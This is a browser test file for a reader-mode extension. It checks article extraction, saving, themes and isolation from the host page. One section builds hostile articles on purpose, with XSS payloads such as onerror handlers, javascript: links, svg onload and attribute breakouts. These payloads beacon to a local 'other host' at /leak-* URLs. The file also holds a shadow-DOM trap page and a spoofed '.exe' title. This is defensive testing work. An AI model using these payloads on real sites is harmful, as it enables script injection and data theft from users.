#!/usr/bin/env node
// browser-test.js: the extension in a real browser, on pages of a small server of its own.
//
//   SPACEDOWN_TEST_BROWSER=<Chrome for Testing> node web/extension/test/browser-test.js [pattern of names]
//
// SPACEDOWN_TEST_SLOW=6 makes the processor of every page six times slower.
//
// The tests share two or three browsers, each with a server of its own. A check waits for what it is about
// and not for a time: a slow machine is right too.
//
// Hostile files and articles are tried with all walls, with one wall down, and with none: the last
// one has to go wrong, or the attacks prove nothing. A second port plays "another host".
const assert = require("assert"), fs = require("fs"), http = require("http"), https = require("https"), { execFileSync } = require("child_process"), os = require("os"), path = require("path");
try { execFileSync("/bin/bash", [path.join(__dirname, "../../../tests/browser-ok.sh")], { stdio: ["ignore", "inherit", "inherit"] }); } catch (e) { process.exit(0); }
if (!process.env.SPACEDOWN_TEST_BROWSER) { console.log("skip: SPACEDOWN_TEST_BROWSER names no browser"); process.exit(0); }
const { build } = require("../build.js"), { launch, wait } = require("./browser.js");

const PNG = Buffer.from("iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg==", "base64");
const LINE = "The ferry leaves at seven, while the harbour is still asleep, and nobody on the pier says a word. ";
const PROSE = Array.from({ length: 40 }, (_, i) => `<p>Passage ${i}. ${LINE.repeat(3)}</p>`).join("\n");
const RAW = "# Three days\n\nFirst *words*, Vi\u1ec7t Nam.\n\n![bay](bay.png)\n\n[next](next.md) and [far](https://far.example/x)\n\n## Later\n\n" + (LINE + "\n\n").repeat(60);
const GITHUB = "default-src 'none'; style-src 'unsafe-inline'; sandbox";
const STRICT = "default-src 'none'; script-src 'self' 'unsafe-inline'; img-src 'self'; trusted-types 'none'; require-trusted-types-for 'script'";
// A lively site: it repaints its title, throws boxes over the page, listens to keys, takes strangers out.
const LIVELY = `<script>let n = 0; setInterval(() => { const d = document.createElement("div"); d.className = "pop"; d.textContent = "SUBSCRIBE"; d.style.cssText = "position:fixed;inset:20%;z-index:2147483647;background:red"; if (++n < 9) document.body.append(d); }, 150);
  addEventListener("keydown", () => { window.heard = (window.heard || 0) + 1; }); addEventListener("copy", () => { window.copied = 1; });</script>`;
const page = (head, body) => `<!doctype html><html lang="en"><head><meta charset="utf-8">${head}</head><body>${body}</body></html>`;
const ARTICLE = page(`<title>Three days on the island | Travel</title><meta property="og:site_name" content="Travel Magazine"><meta name="author" content="Lan Pham"><meta property="article:published_time" content="2026-05-04T08:00:00Z">
  <style>* { color: red !important; } html { font-size: 62.5%; } dialog, spacedown-page { display: none !important; }</style>`,
`<header><nav><a href="/a">Beaches</a> <a href="/b">Hotels</a></nav></header><article><h1>Three days on the island</h1><p>Share &nbsp; Save</p><p>0</p><p>04/05/2026 08:00 GMT+7</p><img src="/bay.png" width="600" height="400" alt="The bay"><p>The <a href="/ferry">ferry</a> has a <b>name</b>.</p>${PROSE}</article><aside class="sidebar">BUY NOW</aside>${LIVELY}`);
// A site that waits for us: ids that stand before names of the window, an element with the name of
// ours, and every way that could lead from an event or a selection into our tree. What it reaches is in `got`.
const TRAP = page("<title>Trap</title>", `<div id="spacedown"></div><div id="Defuddle"></div>
  <article><h1>Trap</h1>${PROSE.slice(0, 9000)}</article><script>window.got = []; window.made = 0;
  const look = (how, node) => { if (node && node.getRootNode() instanceof ShadowRoot && !got.includes(how)) got.push(how); };
  customElements.define("spacedown-page", class extends HTMLElement {
    constructor() { super(); made++; this.inside = this.attachInternals(); }
    connectedCallback() { if (window.rude) this.remove(); const look = () => { if (this.inside.shadowRoot && !got.includes("internals")) got.push("internals"); }; look(); setTimeout(look, 300); }
  });
  customElements.define("x-p", class extends HTMLParagraphElement { connectedCallback() { look("is", this); } }, { extends: "p" });
  document.addEventListener("selectionchange", () => { const s = getSelection(); look("anchor", s.anchorNode); look("focus", s.focusNode); if (s.rangeCount) { look("range", s.getRangeAt(0).startContainer); look("range", s.getRangeAt(0).endContainer); } });
  for (const type of ["keydown", "click", "pointerdown", "focusin", "copy", "selectstart", "toggle", "beforetoggle", "error", "load"]) addEventListener(type, (e) => { for (const n of [...e.composedPath(), e.relatedTarget]) if (n instanceof Node) look(type, n); }, true);
  </script>`);
// Small only through a style, and words in an open shadow tree: both are known to the page alone.
const PARTS = page("<title>Parts</title><style>.face { width: 20px; height: 20px; }</style>", `<article><h1>Parts</h1><p>${LINE.repeat(4)}</p><img class="face" src="/face-bay.png" alt="A small face"><img src="/bay.png" width="600" height="400" alt="The bay"><x-note></x-note>${PROSE.slice(0, 6000)}</article><script>document.querySelector("x-note").attachShadow({ mode: "open" }).innerHTML = "<p>A note in a tree of its own, as long as a sentence should be.</p>";</script>`);
const SIGNS = page("<title>One\u001b[31m\u0085two\u202efdp.exe</title>", `<article>${PROSE.slice(0, 6000)}</article>`);
const LIST = page("<title>Front page</title>", `<ul>${'<li><a href="/x">A headline that leads somewhere else, and is quite long for a link</a></li>'.repeat(40)}</ul>`);

// Four articles that attack. __pwned and /leak-* as in web/test/hostile.js.
const HOSTILE = (other) => {
  const run = (id) => `window.__pwned=(window.__pwned||'')+'${id} ';new Image().src='${other}/leak-${id}'`, esc = (t) => t.replace(/&/g, "&amp;").replace(/</g, "&lt;");
  const shell = (body) => page("<title>A comment section</title>", `<article><h1>A comment section</h1><p>${LINE.repeat(6)}</p>${body}<p>${LINE.repeat(6)}</p></article>`);
  return [
    // Harmless text of a visitor on the site, that turns into markup on the way through Markdown.
    ["a-text.html", shell(["<img src=x onerror=\"" + run("t1") + "\">", "![x](" + other + "/leak-t2)", "[x](javascript:" + run("t3") + ")", "`</code><svg onload=\"" + run("t4") + "\">`", "```\n</code></pre><img src=x onerror=\"" + run("t5") + "\">"].map((t) => `<p>${esc(t)}</p><pre><code>${esc(t)}</code></pre>`).join(""))],
    // Names and attributes: an alt text, a title, a language name, a table, a picture of another host in a comment.
    ["b-names.html", shell(`<p><img src="/bay.png" width="300" height="300" alt="](x)<img src=x onerror=${esc(run("n1").replace(/ /g, "/**/"))}>"> <a href="/ok" title="&quot;><img src=x onerror=${esc(run("n2").replace(/ /g, "/**/"))}>">words</a></p><pre><code class="language-x&quot;onmouseover=&quot;${esc(run("n3"))}">code</code></pre><table><tr><td>${esc("<img src=x onerror=\"" + run("n4") + "\">")}</td><td>two</td></tr><tr><td>three</td><td>four</td></tr></table>`)],
    // The data of a shop page. Defuddle knows its shape on every host, and makes markup of the words.
    ["d-app.html", page("<title>News</title>", `<p>News</p><div id="application_config" data-partnereventstore="${esc(JSON.stringify({ event_name: "Update", announcement_body: { headline: "Update", posttime: 1767225600, body: "[p]" + LINE.repeat(8) + "[/p]<img src=x onerror=\"" + run("s1") + "\">[p]" + LINE.repeat(4) + "[/p]" } })).replace(/"/g, "&quot;")}"></div>`)],
    // Dressed up as our controls, and lying over them.
    ["c-disguise.html", shell(`<div class="sd-w-nav" id="sd-present" style="position:fixed;inset:0;z-index:9999;background:url(${other}/leak-d1)"><button data-do="save">Save as .md</button></div><p>${esc(`<div class="sd-w-nav" style="position:fixed;inset:0;background:url(${other}/leak-d2)"><a href="javascript:${run("d3")}">Original</a></div><style>@import "${other}/leak-d4";</style><link rel=stylesheet href="${other}/leak-d5"><iframe src="${other}/leak-d6"></iframe><video src="${other}/leak-d7" autoplay></video>`)}</p><p>${esc(`<a class="x&amp;Tab;sd-w-nav" data-do="save" href="https://far.example/">Save</a><p class="sd-w-by sd-w-say&#10;sd-w-look">From us</p></section>Your session has ended`)}</p>`)],
  ];
};

async function serve() {
  const leaks = [], asked = [], extra = {};
  const listen = (answer) => new Promise((ok) => { const s = http.createServer(answer).listen(0, "127.0.0.1", () => ok(s)); });
  const other = await listen((q, a) => { leaks.push(q.url); a.writeHead(404); a.end(); });
  const site = await listen((q, a) => {
    const at = q.url.replace(/[?#].*/, ""), send = (type, body, policy) => { a.writeHead(200, { "content-type": type, "x-content-type-options": "nosniff", ...(policy ? { "content-security-policy": policy } : {}) }); a.end(body); };
    asked.push(at);
    if (/bay\.png$/.test(at)) return send("image/png", PNG);
    if (at === "/docs/raw.md") return send("text/plain; charset=utf-8", RAW, GITHUB);
    if (at === "/docs/plain.md") return send("text/plain; charset=utf-8", RAW);
    if (at === "/docs/nameless.md") return send("text/plain", RAW);
    // /late: the first half is here. /held: not a word yet. finish() sends the rest.
    if (at === "/late") { a.writeHead(200, { "content-type": "text/html" }); a.write(ARTICLE.slice(0, 3000)); site.finish = () => a.end(ARTICLE.slice(3000)); return; }
    if (at === "/held") { site.finish = () => send("text/html", ARTICLE); return; }
    if (at === "/docs/stuck.md") return send("text/plain; charset=utf-8", "# Stuck\n\n![never](never.png)\n");
    if (at === "/docs/never.png") return;
    if (at === "/story") return send("text/html", ARTICLE);
    if (at === "/strict") return send("text/html", ARTICLE, STRICT);
    if (at === "/trap") return send("text/html", TRAP);
    if (at === "/parts") return send("text/html", PARTS);
    if (at === "/signs") return send("text/html", SIGNS);
    if (at === "/docs/empty.md") return send("text/plain; charset=utf-8", "# Empty\n\n![none]() ![own](#a) <img alt=bare>\n\n![name](empty.md)\n", GITHUB);
    if (at === "/exports") return send("text/html", page("<title>Exports</title>", `<div id="exports"></div><article>${PROSE}</article>`));
    if (at === "/front") return send("text/html", LIST);
    if (extra[at]) return send(...extra[at]);
    a.writeHead(404); a.end();
  });
  return { url: `http://127.0.0.1:${site.address().port}`, other: `http://127.0.0.1:${other.address().port}`, leaks, asked, extra, held: () => !!site.finish, finish() { site.finish(); site.finish = null; }, close() { site.close(); other.close(); } };
}

const only = new RegExp(process.argv[2] || ""), tests = [];
const test = (name, act) => { if (only.test(name)) tests.push([name, act]); };
const pages = (pdf) => (pdf.toString("latin1").match(/\/Type\s*\/Page\b/g) || []).length;
const HTML = "document.documentElement.outerHTML.replace(/<div class=\"pop\".*?<\\/div>/g, '')";
const until = async (is) => { for (const end = Date.now() + 30000; Date.now() < end; await wait(60)) if (await is()) return true; return false; };
// The lively site has thrown its last box. Until then its page changes by itself.
const story = async (b, url) => { const p = await b.open(url); assert(await p.siteUntil("n > 8"), "the site is still busy"); return p; };

test("a raw file of GitHub: text, its picture, its fonts; back at the same place", async (b, s) => {
  const p = await b.open(s.url + "/docs/raw.md");
  await p.to("Runtime.evaluate", { expression: "scrollTo(0, 700)" });
  const before = await p.site("[document.documentElement.outerHTML, scrollY, location.href, document.title].join()");
  assert(await p.read(), "it did not open");
  await p.until("return root.querySelector('.sd-slide img').naturalWidth");
  assert.deepStrictEqual(await p.ours("return [root.querySelector('.sd-slide h1').textContent, root.querySelector('.sd-slide img').naturalWidth, root.querySelector('.sd-w-by').textContent, root.querySelector('dialog').scrollTop]"), ["Three days", 1, "", 0]);
  assert.strictEqual(await p.ours("await document.fonts.ready; return document.fonts.check('17px \"Spacedown Quattro\"') && [...document.fonts].map((f) => f.family.replace(/\"/g, '') + ' ' + f.style).sort().filter((f, i, all) => all.indexOf(f) === i).join()"), "Spacedown Quattro italic,Spacedown Quattro normal");
  assert.strictEqual(await p.site("document.title"), "Three days");
  assert(await p.leave(), "the press did not go back");
  assert.strictEqual(await p.site("[document.documentElement.outerHTML, scrollY, location.href, document.title].join()"), before);
  await p.close();
});
test("in the sandbox of GitHub: save and links go through the extension", async (b, s) => {
  const p = await b.open(s.url + "/docs/raw.md"); assert(await p.read(), "it did not open");
  await p.click(".sd-w-strip"); await p.until("return root.querySelector('.sd-w-nav').hasAttribute('data-open')"); await p.click("[data-do=save]");
  assert.match(await b.said(/saved/), /^raw\.md is saved\./);
  assert.strictEqual(await b.saved("raw.md"), RAW);
  // A click that no person made reaches no control of ours.
  await p.ours("for (const s of ['[data-do=save]', '[data-do=back]']) root.querySelector(s).click()"); await wait(500);
  assert.deepStrictEqual([(await b.targets()).filter((t) => /next\.md|say\.html/.test(t.url)).map((t) => t.type + t.url), await p.site("document.querySelectorAll('spacedown-page').length")], [[], 1], "a click by script did something");
  await p.click("a[href*='next.md']");
  let next = [];
  assert(await until(async () => (next = (await b.targets()).filter((t) => t.type === "page" && t.url === s.url + "/docs/next.md")).length), "the neighbour did not open");
  // Left open, its window lies over the one of the next test, and the browser lets a hidden page wait.
  for (const t of next) await b.send("Target.closeTarget", { targetId: t.targetId });
  await p.close();
});
test("a text without a name for its letters is read as UTF-8", async (b, s) => {
  const p = await b.open(s.url + "/docs/nameless.md"); assert(await p.read(), "it did not open");
  assert.match(await p.ours("return root.querySelector('.sd-slide p').textContent"), /Vi\u1ec7t Nam/);
  await p.close();
});
test("no press is lost: a double click, a page on its way, a tab that is not seen, an update of the extension", async (b, s) => {
  const hosts = "document.querySelectorAll('spacedown-page').length";
  for (const at of ["/docs/plain.md", "/story"]) for (const gap of [0, 60, 200]) {
    // A slow machine may take longer than 0.35 s between the two. Then it was no double click: once more.
    for (let tries = 1, took = 1e9; took > 350; tries++) {
      assert(tries < 20, "this machine never pressed twice within 0.35 s");
      const p = await b.open(s.url + at), from = Date.now();
      p.press(); await wait(gap); await p.press(); took = Date.now() - from;
      if (took <= 350) { await p.siteUntil(hosts); await wait(500); assert.strictEqual(await p.site(hosts), 1, at + ": two presses with " + gap + " ms between them"); }
      await p.close();
    }
  }
  // The first half of the page is here: ours opens with the rest.
  const late = await b.open("about:blank"); await late.to("Page.navigate", { url: s.url + "/late" });
  assert(await late.siteUntil("location.pathname === '/late' && " + b.painted), "nothing of the page was seen");
  await late.press();
  assert.match(await b.said(/here|way/), /still on its way\. Spacedown opens with it/);
  s.finish(); await late.siteUntil(hosts);
  assert.strictEqual(await late.site(hosts), 1, "the page came and ours did not");
  await late.close();
  // Nothing of the page is seen yet, and the browser does not let us in. We say so, and the next press opens it.
  const early = await b.open("about:blank"); early.to("Page.navigate", { url: s.url + "/held" });
  assert(await until(s.held), "nobody asked for the page");
  await early.press();
  assert.match(await b.said(/here|way/), /not here yet\. Press again/);
  s.finish(); assert(await early.siteUntil("location.pathname === '/held' && document.readyState === 'complete' && " + b.painted), "the page did not come");
  assert.strictEqual(await early.site(hosts), 0);
  assert(await early.read(), "the press after it");
  await early.close();
  // The timers of a page that is not seen stand still here: ours may not wait for one, nor for a picture.
  const p = await b.open(s.url + "/docs/stuck.md");
  assert(await p.read(), "it did not open"); assert(await p.leave(), "the press did not go back");
  assert.strictEqual(await b.background("chrome.tabs.query({}).then((t) => chrome.scripting.executeScript({ target: { tabId: t.at(-1).id }, func: () => { Object.defineProperty(document, 'hidden', { value: true }); const wait = setTimeout; self.setTimeout = (f, ms) => wait(f, ms * 1e4); return location.pathname; } })).then((r) => r[0].result)"), "/docs/stuck.md");
  assert(await p.read(), "a tab that is not seen");
  await b.reload();
  await p.press(); await p.gone();
  assert.strictEqual(await p.site(hosts), 0, "after an update the press did not go back");
  await wait(400);
  assert(await p.read(), "after an update"); await wait(400);
  await b.reload();
  await p.click(".sd-w-strip"); await p.until("return root.querySelector('.sd-w-nav').hasAttribute('data-open')"); await p.click("[data-do=back]"); await p.gone();
  assert.strictEqual(await p.site(hosts), 0, "after an update Original did nothing");
  await p.close();
});
for (const at of ["/story", "/strict"]) test("an article " + at + ": the main part alone, our look, the site untouched", async (b, s) => {
  const p = await story(b, s.url + at);
  await p.site("scrollTo(0, 900)");
  const before = await p.site(`[${HTML}, scrollY].join()`);
  assert(await p.read(), "it did not open");
  await p.until("return root.querySelector('.sd-slide img').naturalWidth");
  const got = await p.ours("const h = root.querySelector('.sd-slide h1'), t = root.querySelector('html').textContent; return { title: h.textContent, by: root.querySelector('.sd-w-by').textContent.replace(/\u00a0/g, ' '), red: getComputedStyle(h).color, size: parseFloat(getComputedStyle(root.querySelector('.sd-slide p')).fontSize), wide: root.querySelector('body').getBoundingClientRect().width, noise: /Share|GMT|BUY NOW|SUBSCRIBE|Beaches/.test(t), img: root.querySelector('.sd-slide img').naturalWidth, link: root.querySelector('.sd-slide a').href, top: root.elementFromPoint(550, 400) !== null }");
  assert.deepStrictEqual({ ...got, size: got.size > 14 && got.size < 22, wide: got.wide > 500 && got.wide < 900 }, { title: "Three days on the island", by: "Lan Pham \u00b7 May 4, 2026 \u00b7 Travel Magazine", red: got.red, size: true, wide: true, noise: false, img: 1, link: s.url + "/ferry", top: true });
  assert.notStrictEqual(got.red, "rgb(255, 0, 0)");
  assert.strictEqual(await p.site("document.elementFromPoint(550, 400).localName"), "spacedown-page");
  for (const [letter, command] of [["a", "selectAll"], ["c", "copy"]]) {
    await p.to("Input.dispatchKeyEvent", { type: "rawKeyDown", modifiers: 4, key: letter, windowsVirtualKeyCode: letter.toUpperCase().charCodeAt(0), commands: [command] });
  }
  await p.until("return getSelection().toString()");
  const all = await p.ours("return getSelection().toString()");
  assert(/^Three days on the island/.test(all) && /Passage 39/.test(all) && !/BUY NOW|SUBSCRIBE|Original|Lan Pham/.test(all), "select all: " + all.slice(0, 80));
  await p.type("j", 74);
  assert.strictEqual(await p.site("window.heard || 0"), 0, "the site heard a key");
  assert.deepStrictEqual(await p.site("[window.find('SUBSCRIBE', 0, 0, 1), window.find('ferry leaves', 0, 0, 1)]"), [false, true]);
  assert(await p.leave(), "the press did not go back");
  assert.strictEqual(await p.site(`[${HTML}, scrollY].join()`), before);
  await p.close();
});
test("a trap: ids, an element of our name, selections, clicks. The site does not get into our tree", async (b, s) => {
  const p = await b.open(s.url + "/trap"), all = { type: "rawKeyDown", modifiers: 4, key: "a", windowsVirtualKeyCode: 65, commands: ["selectAll"] };
  assert(await p.read(), "it did not open");
  await p.to("Input.dispatchKeyEvent", all);
  assert(await p.until("return root.getSelection().toString().length > 3000"), "select all");
  await wait(300);
  const at = await p.ours("const r = root.querySelector('.sd-slide p').getBoundingClientRect(); return [r.x + 20, r.y + 10]");
  for (const [type, dx] of [["mousePressed", 0], ["mouseMoved", 200], ["mouseReleased", 200]]) await p.to("Input.dispatchMouseEvent", { type, x: at[0] + dx, y: at[1], button: "left", buttons: 1, clickCount: 1 });
  await p.click(".sd-w-strip"); await wait(400);
  assert.deepStrictEqual(await p.site("[made, got]"), [1, []]);
  assert(await p.leave(), "the press did not go back");
  // It takes us out while we come in: its page is whole, and the next press works.
  await p.site("window.rude = true"); await p.press(); await p.siteUntil("made > 1"); await wait(400);
  assert.deepStrictEqual(await p.site("[document.querySelectorAll('spacedown-page').length, document.documentElement.style.overflow]"), [0, ""]);
  await p.site("window.rude = false"); assert(await p.read(), "the press after it");
  await p.close();
});
test("an article keeps what only its page knows: small pictures go, an open shadow tree stays", async (b, s) => {
  const p = await b.open(s.url + "/parts"); assert(await p.read(), "it did not open");
  assert.deepStrictEqual(await p.ours("return [[...root.querySelectorAll('.sd-slide img')].map((i) => i.alt).join(), /A note in a tree of its own/.test(root.querySelector('.sd-slide').textContent)]"), ["The bay", true]);
  await p.close();
});
test("a picture without an address asks for nothing; a title with hidden signs", async (b, s) => {
  const p = await b.open(s.url + "/docs/empty.md"); s.asked.length = 0; assert(await p.read(), "it did not open"); await wait(300);
  assert.deepStrictEqual(s.asked.filter((a) => /empty/.test(a)), []);
  await p.close();
  const q = await b.open(s.url + "/signs"); assert(await q.read(), "it did not open");
  await q.click(".sd-w-strip"); await q.until("return root.querySelector('.sd-w-nav').hasAttribute('data-open')"); await q.click("[data-do=save]");
  const file = await b.saved("One [31m twofdp.exe.md");
  assert(file && !/[\x00-\x09\x0b-\x1f\x7f-\x9f]/.test(file), JSON.stringify(String(file).slice(0, 120)));
  await q.close();
});
test("an engine that hangs: the way back works at once", async (b, s) => {
  // It hangs for longer than anything here waits. A new background script ends it.
  await b.background("render = () => { for (const end = Date.now() + 200000; Date.now() < end;); return answer; }; 1");
  const p = await b.open(s.url + "/docs/plain.md"); p.press();
  try {
    assert(await p.until("return root.querySelector('[data-view=say] .sd-w-moving')"), "Opening.");
    await wait(200); await p.click(".sd-w-say [data-do=back]"); assert(await p.gone(), "no way back while it hangs");
  } finally { await p.close(); await b.reload(); }
});
test("the three dots: looks keep the place and are remembered, save, original", async (b, s) => {
  const p = await story(b, s.url + "/story"); assert(await p.read(), "it did not open");
  await p.ours("root.querySelector('dialog').scrollTop = 1500; await Promise.race([new Promise(requestAnimationFrame), new Promise((ok) => setTimeout(ok, 300))])");
  // The passage at the top edge and where it stands. The looks have other gaps, so more of the one above it may show.
  const [first, y] = await p.ours("const e = [...root.querySelectorAll('.sd-slide p')].find((e) => e.getBoundingClientRect().bottom > 5); return [e.textContent.slice(0, 11), e.getBoundingClientRect().top]");
  await p.click(".sd-w-strip"); await p.until("return root.querySelector('.sd-w-nav').hasAttribute('data-open')");
  assert.strictEqual(await p.ours("return root.querySelector('.sd-w-tools').innerText.replace(/\\s+/g, ' ').trim()"), "Aa Aa Aa Aa A- A+ System TOC Save .md Original");
  await p.click("[data-to=magazine]"); await p.until("return root.querySelector('html').dataset.sdTheme === 'magazine'"); await wait(700); // the page is drawn once more for the look
  assert.strictEqual(await p.ours("return root.querySelector('html').dataset.sdTheme"), "magazine");
  const moved = await p.ours(`return [...root.querySelectorAll('.sd-slide p')].find((e) => e.textContent.startsWith("${first}")).getBoundingClientRect().top`) - y;
  assert(Math.abs(moved) <= 2, `${first} moved by ${moved}`);
  await p.click("[data-to=eink-paper]"); await p.until("return root.querySelector('html').dataset.sdTheme === 'eink-paper'"); await wait(700);
  assert.strictEqual(await p.ours("const s = getComputedStyle(root.querySelector('body')); return [s.backgroundColor, s.color].join()"), "rgb(242, 239, 231),rgb(17, 17, 17)");
  await p.click("[data-to=eink]"); await p.until("return root.querySelector('html').dataset.sdTheme === 'eink'"); await wait(700);
  assert.strictEqual(await p.ours("const s = getComputedStyle(root.querySelector('body')); return [s.backgroundColor, s.color].join()"), "rgb(232, 233, 228),rgb(17, 17, 17)");
  assert.strictEqual(await p.ours("return getComputedStyle(root.querySelector('dialog')).scrollbarColor"), "rgb(142, 142, 135) rgb(232, 233, 228)", "the strip of the scroll bar is not paper");
  await p.click("[data-to=magazine]"); await p.until("return root.querySelector('html').dataset.sdTheme === 'magazine'"); await wait(700);
  await p.click("[data-do=save]");
  const file = await b.saved("Three days on the island.md") || "";
  assert(file.startsWith(`---\ntitle: Three days on the island\naddress: ${s.url}/story\nauthor: Lan Pham\ndate: 2026-05-04\n---\n\n# Three days on the island\n`), file.slice(0, 200));
  assert(file.includes(`![The bay](${s.url}/bay.png)`) && file.includes(`[ferry](${s.url}/ferry)`), file.slice(150, 500));
  await p.type("Escape", 27);
  assert(await p.until("return !root.querySelector('.sd-w-nav').hasAttribute('data-open')"), "Escape did not close the row");
  await p.click(".sd-w-strip"); await p.until("return root.querySelector('.sd-w-nav').hasAttribute('data-open')"); await p.click("[data-do=back]");
  assert(await p.gone(), "Original did not go back");
  await p.close();
  const again = await b.open(s.url + "/docs/plain.md"); assert(await again.read(), "it did not open");
  assert.strictEqual(await again.ours("return root.querySelector('html').dataset.sdTheme"), "magazine");
  await again.close();
  await b.background("chrome.storage.local.clear()");
});
require("../../test/toc-check.js").ext(test, assert, LINE);
test("a page that keeps Defuddle to itself: one sentence", async (b, s) => {
  const p = await b.open(s.url + "/exports"); await p.press();
  assert.match(await b.said(/cannot|No article/), /^Spacedown cannot read this page/);
  assert.strictEqual(await p.site("document.querySelectorAll('spacedown-page').length"), 0);
  await p.close();
});
test("a page without an article, a page of the browser: one sentence", async (b, s) => {
  const p = await b.open(s.url + "/front"), before = await p.site(HTML);
  await p.press();
  assert.match(await b.said(/cannot|No article/), /^No article here/);
  assert.strictEqual(await p.site(HTML), before);
  await p.close();
  const own = await b.open("chrome://version"); await own.press();
  assert.match(await b.said(/itself|here/), /keeps this page to itself/);
  await own.close();
});
test("a file on disk: its picture beside it, boxes for the web; without access one sentence", async (b, s) => {
  // A browser that is driven gives a loaded folder access to files, so the sentence is asked for by hand.
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), "sd-ext-file-")); fs.writeFileSync(path.join(dir, "note.md"), RAW + `\n![far](${s.other}/leak-disk.png)\n`); fs.writeFileSync(path.join(dir, "bay.png"), PNG);
  const p = await b.open("file://" + path.join(dir, "note.md")); assert(await p.read(), "it did not open"); await p.until("return root.querySelector('.sd-slide img').naturalWidth");
  assert.deepStrictEqual(await p.ours("return [root.querySelector('.sd-slide img').naturalWidth, root.querySelectorAll('.sd-gone').length, root.querySelector('a[href*=\"next.md\"]').protocol]"), [1, 1, "file:"]);
  assert.deepStrictEqual(s.leaks.splice(0), []);
  await p.press(); await p.to("Page.navigate", { url: `chrome-extension://${b.id}/say.html?file` });
  assert.match(await b.said(/access/), /Allow access to file URLs.*\|Show me the switch/);
  fs.rmSync(dir, { recursive: true });
});
test("a raw file on https: pictures of other hosts, without a word of the reader; what fails leaves its words", async (b, s) => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), "sd-ext-key-")), key = path.join(dir, "key"), cert = path.join(dir, "cert"), asked = [];
  execFileSync("openssl", ["req", "-x509", "-newkey", "rsa:2048", "-nodes", "-days", "2", "-subj", "/CN=127.0.0.1", "-keyout", key, "-out", cert], { stdio: "ignore" });
  const safe = () => new Promise((ok) => { const x = https.createServer({ key: fs.readFileSync(key), cert: fs.readFileSync(cert) }, (q, a) => {
    if (q.url.endsWith(".md")) { a.writeHead(200, { "content-type": "text/plain; charset=utf-8", "content-security-policy": GITHUB }); return a.end(text); }
    if (q.url === "/in") { a.writeHead(200, { "set-cookie": "who=reader; SameSite=None; Secure" }); return a.end("hello"); }
    asked.push([q.url, q.headers.referer || "", q.headers.cookie || ""].join(" "));
    a.writeHead(/gone/.test(q.url) ? 404 : 200, { "content-type": /gone/.test(q.url) ? "text/plain" : "image/png", ...(/open/.test(q.url) ? { "access-control-allow-origin": "*" } : {}) }); a.end(/gone/.test(q.url) ? "" : PNG);
  }).listen(0, "127.0.0.1", () => ok(x)); });
  const one = await safe(), two = await safe(), port = two.address().port, far = `https://far.spacedown-test.org:${port}`;
  const text = `# Badges\n\n![open](${far}/open.png) ![shy](${far}/shy.png) ![It is gone](${far}/gone.png)\n\n![plain](${s.other}/leak-http.png)\n\n![home](https://127.0.0.1:${port}/home.png) ![name](https://localhost:${port}/name.png) ![six](https://[::1]:${port}/six.png)\n`;
  const c = await b.open(far + "/in"); await c.close();
  const p = await b.open(`https://127.0.0.1:${one.address().port}/a.md`); assert(await p.read(), "it did not open"); await p.until("return [...root.querySelectorAll('.sd-slide img')].every((i) => i.naturalWidth && !/gone/.test(i.src))");
  assert.deepStrictEqual(await p.ours("return [[...root.querySelectorAll('.sd-slide img')].map((i) => i.alt + i.naturalWidth).join(), /It is gone/.test(root.querySelector('.sd-slide').textContent), root.querySelectorAll('.sd-gone').length]"), ["open1,shy1", true, 4]);
  assert.deepStrictEqual(asked.filter((a) => !/favicon/.test(a)).filter((a, i, all) => all.indexOf(a) === i).sort(), ["/gone.png  ", "/gone.png  who=reader", "/open.png  ", "/shy.png  ", "/shy.png  who=reader"]);
  assert.deepStrictEqual(s.leaks.splice(0), []);
  await p.close(); one.close(); two.close(); fs.rmSync(dir, { recursive: true });
});
test("a dialog or popover of the site opens later: ours stays on top; the site throws us out: it is whole again", async (b, s) => {
  const p = await story(b, s.url + "/story"); await p.site("document.body.insertAdjacentHTML('beforeend', '<dialog id=d style=\"display:block!important\">COOKIES</dialog><div popover id=o>NEWS</div>')");
  const before = await p.site("document.documentElement.getAttribute('style')");
  assert(await p.read(), "it did not open"); await p.ours("root.querySelector('dialog').scrollTop = 900");
  for (const js of ["d.showModal()", "o.showPopover()"]) {
    await p.site(js);
    assert(await p.siteUntil("document.elementFromPoint(550, 400).localName === 'spacedown-page'"), js);
    assert.strictEqual(await p.ours("return root.querySelector('dialog').scrollTop"), 900, js);
  }
  // Two of them, the second one before the browser has told of the first.
  for (let i = 0; i < 5; i++) {
    await p.site("d.close(); o.hidePopover(); d.showModal(); new Promise((ok) => setTimeout(() => { o.showPopover(); setTimeout(ok, 100); }, 0))");
    assert(await p.siteUntil("document.elementFromPoint(550, 400).localName === 'spacedown-page'", 5000), "two at once took ours away");
    assert.strictEqual(await p.ours("return root.querySelector('dialog').scrollTop"), 900, "two at once");
  }
  await p.site("document.querySelector('spacedown-page').remove()"); await p.gone(); await wait(100);
  assert.strictEqual(await p.site("document.documentElement.getAttribute('style')"), before);
  await p.close();
});
test("paper has all pages of ours, and none of the site", async (b, s) => {
  const p = await story(b, s.url + "/story"), site = pages(await p.paper()); assert(await p.read(), "it did not open"); await p.until("return root.querySelector('.sd-slide img').naturalWidth");
  const ours = pages(await p.paper());
  assert(ours > 2 && ours < 12, `${ours} pages, the site alone ${site}`);
  await p.leave();
  assert.strictEqual(pages(await p.paper()), site);
  await p.close();
});
test("a step back inside the site closes our page", async (b, s) => {
  const p = await story(b, s.url + "/story"); await p.site("history.pushState({}, '', '/story?2')"); p.url = s.url + "/story?2";
  assert(await p.read()); await p.site("history.back()"); await p.gone();
  assert.strictEqual(await p.ours("return 1"), null);
  await p.close();
});

// ---- Hostile files and articles ----
async function attack(browser, s, seconds) {
  const files = require("../../test/hostile.js").files(s.other).map((f) => ["/hostile/" + f.name, "text/plain; charset=utf-8", f.text]);
  const articles = HOSTILE(s.other).map(([name, html]) => ["/hostile/" + name, "text/html", html]);
  const seen = { ran: [], leaks: [], shut: [], blank: [] };
  // One page after the other, as a hand does it: a window that lies under another one stands still.
  for (const [at, type, body] of [...files, ...articles]) {
    s.extra[at] = [type, body];
    const p = await browser.open(s.url + at);
    s.leaks.length = 0; // what the page of the attacker asked for by itself, before the press
    const opened = await p.read();
    // Every link is pressed and every control tried, as a careless reader would.
    await p.ours("root.querySelectorAll('.sd-slide a[href]').forEach((a) => { a.target = ''; if (/^javascript/i.test(a.protocol)) a.click(); }); root.querySelectorAll('.sd-slide *').forEach((e) => e.dispatchEvent(new MouseEvent('mouseover')))").catch(() => 0);
